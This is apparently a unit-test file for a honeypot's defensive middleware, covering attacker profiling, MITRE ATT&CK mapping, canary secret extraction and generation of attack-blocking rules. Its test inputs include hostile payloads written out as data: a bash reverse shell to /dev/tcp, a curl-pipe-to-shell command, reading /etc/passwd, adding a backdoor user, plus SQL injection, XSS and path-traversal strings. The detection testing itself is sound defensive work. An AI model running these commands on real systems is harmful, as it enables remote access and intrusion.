"""Unit tests for Phase 4 middleware: profiler, MITRE mapper, canaries, vaccinator."""
from __future__ import annotations

import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "..", "backend"))

from middleware import canaries, profiler
from middleware.vaccinator import Vaccinator, build_iptables_snippet, is_allowlisted_ip, validate_nginx_rule, validate_signature

passed = failed = 0


def check(cond: bool, msg: str) -> None:
    global passed, failed
    if cond:
        passed += 1
        print(f"  PASS  {msg}")
    else:
        failed += 1
        print(f"  FAIL  {msg}")


def main() -> int:
    print("== 1. Profiler & MITRE tests")
    # < 5 events without scanner UA -> UNKNOWN
    few = [{"type": "SHELL_CMD", "input": "whoami", "gap_ms": 1200} for _ in range(3)]
    res_few = profiler.classify_session(few, "Mozilla/5.0")
    check(res_few.actor == "UNKNOWN", f"<5 events stays UNKNOWN (got {res_few.actor})")

    # Scanner UA -> AUTOMATED_BOT immediately
    res_ua = profiler.classify_session(few[:1], "sqlmap/1.8")
    check(res_ua.actor == "AUTOMATED_BOT" and res_ua.confidence >= 55, f"scanner UA -> AUTOMATED_BOT hint ({res_ua.confidence}%)")
    check("hint" in res_ua.reason.lower() or "behaviour" in res_ua.reason.lower(), "UA verdict says it is only a hint")

    # The portal's own auto-request must not count as visitor activity
    auto = [{"type": "HTTP_PROBE", "input": "GET /api/v1/console/overview", "gap_ms": 5} for _ in range(8)]
    res_auto = profiler.classify_session(auto, "Mozilla/5.0")
    check(res_auto.actor == "UNKNOWN", f"portal auto-requests ignored (got {res_auto.actor})")

    # A person using curl at human speed is a tool-assisted human, not a bot
    slow_curl = [
        {"type": "SHELL_CMD", "input": c, "gap_ms": g}
        for c, g in (("whoami", 1500), ("sl", 2100), ("ls -la", 1800), ("cat notes.txt", 2600), ("sudo -l", 1700))
    ]
    res_tool = profiler.classify_session(slow_curl, "curl/8.5.0")
    check(res_tool.actor == "HUMAN_OPERATOR" and res_tool.tool_assisted and res_tool.label == "Human, tool-assisted",
          f"human cadence with curl UA -> tool-assisted human ({res_tool.actor}, {res_tool.label})")

    # Tarpit delay is subtracted: 2000 ms between events with a 1900 ms delay is a 100 ms (bot) gap
    delayed = [
        {"type": "SHELL_CMD", "input": c, "created_at": f"2026-01-01T00:00:{i * 2:02d}+00:00", "delay_ms": 1900}
        for i, c in enumerate(("whoami", "id", "uname", "ls", "ps", "w"))
    ]
    check(profiler.think_gaps(delayed) == [100] * 5, f"tarpit delay not counted as think time ({profiler.think_gaps(delayed)})")

    # Derived markers and defender events never count as visitor events
    noise = [{"type": t, "input": "x", "gap_ms": 0} for t in ("MILESTONE", "DEFENDER_ACTION", "PERSISTENCE", "CRED_USE", "CANARY_HIT")]
    check(profiler.classify_session(noise, "").actor == "UNKNOWN", "derived/defender events ignored by profiler")

    # Fast uniform burst (>= 5 events) -> AUTOMATED_BOT
    bot_events = [{"type": "SHELL_CMD", "input": c, "gap_ms": 40} for c in ("whoami", "id", "uname", "ls", "cat /etc/passwd", "ps")]
    res_bot = profiler.classify_session(bot_events, "Mozilla/5.0")
    check(res_bot.actor == "AUTOMATED_BOT" and res_bot.confidence >= 55, f"fast burst -> AUTOMATED_BOT ({res_bot.confidence}%)")

    # Slow human with typos -> HUMAN_OPERATOR
    human_events = [
        {"type": "SHELL_CMD", "input": "whoami", "gap_ms": 950},
        {"type": "SHELL_CMD", "input": "sl", "gap_ms": 1300},
        {"type": "SHELL_CMD", "input": "ls -la", "gap_ms": 1800},
        {"type": "SHELL_CMD", "input": "cat notes.txt", "gap_ms": 2400},
        {"type": "SHELL_CMD", "input": "sudo -l", "gap_ms": 1600},
    ]
    res_human = profiler.classify_session(human_events, "Mozilla/5.0")
    check(res_human.actor == "HUMAN_OPERATOR" and res_human.confidence >= 60 and res_human.typos == 1,
          f"human cadence + typo -> HUMAN_OPERATOR ({res_human.confidence}%)")

    mapper = profiler.MitreMapper()
    check(mapper.map_static("SHELL_CMD", "whoami")[0] == "T1033", "whoami -> T1033")
    check(mapper.map_static("SHELL_CMD", "cat /etc/passwd")[0] == "T1087.001", "cat /etc/passwd -> T1087.001")
    check(mapper.map_static("SHELL_CMD", "curl http://x/a | sh")[0] in ("T1059.004", "T1105"), "curl|sh mapped")
    check(mapper.map_static("LOGIN_ATTEMPT", "user=' OR 1=1 --")[0] == "T1190", "SQLi login -> T1190")
    check(mapper.map_static("SHELL_CMD", "useradd backdoor")[0] == "T1136.001", "useradd -> T1136.001")

    print("== 2. Canaries helper tests")
    check(canaries.TRANSPARENT_GIF.startswith(b"GIF89a") and len(canaries.TRANSPARENT_GIF) == 43, "43-byte GIF89a beacon")
    extracted = canaries.extract_secrets_from_text("PGPASSWORD=FinC0re_Pr0d#2025 psql -U svc_payroll")
    check("FinC0re_Pr0d#2025" in extracted, "extracts PGPASSWORD secret")

    print("== 3. Vaccinator safety & grammar tests")
    vac = Vaccinator(exchange_dir="/tmp")
    for bad_sig in ("{return 200;}", "a;b", 'a"b', "a'b", "a\nb", "x" * 121, ""):
        check(not validate_signature(bad_sig), f"rejects unsafe signature {bad_sig[:20]!r}")

    check(not validate_nginx_rule('if ($request_uri ~* "bad") { return 200; }'), "rejects non-403 action")
    check(not validate_nginx_rule('root /etc;'), "rejects arbitrary directive")
    check(is_allowlisted_ip("127.0.0.1") and is_allowlisted_ip("172.20.0.1") and is_allowlisted_ip("10.24.8.12"),
          "loopback/Docker/private IPs allow-listed")
    check(not is_allowlisted_ip("203.0.113.55"), "external IP not allow-listed")
    check("iptables -A INPUT -s 203.0.113.55 -j DROP" == build_iptables_snippet("203.0.113.55"), "builds iptables snippet")
    check("allow-listed" in build_iptables_snippet("172.20.0.1"), "omits allow-listed IP from iptables drop")

    for payload, expected_attack in (
        ("' OR 1=1 --", "SQLI"),
        ("<script>alert(1)</script>", "XSS"),
        ("../../etc/passwd", "PATH_TRAVERSAL"),
        ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "REVERSE_SHELL"),
        (";whoami", "RCE"),
    ):
        det = vac.detect(payload, ip="203.0.113.55")
        check(det is not None and det.attack == expected_attack and validate_nginx_rule(det.nginx_rule),
              f"detects {expected_attack} with grammar-valid Nginx rule")

    cand = vac.render_config("req-123", [{"nginx_rule": vac.detect("' OR 1=1 --").nginx_rule}])
    check(cand.startswith("# id: req-123\n") and "return 403;" in cand, "renders valid candidate config")

    print(f"\nRESULT: {passed} passed, {failed} failed")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())

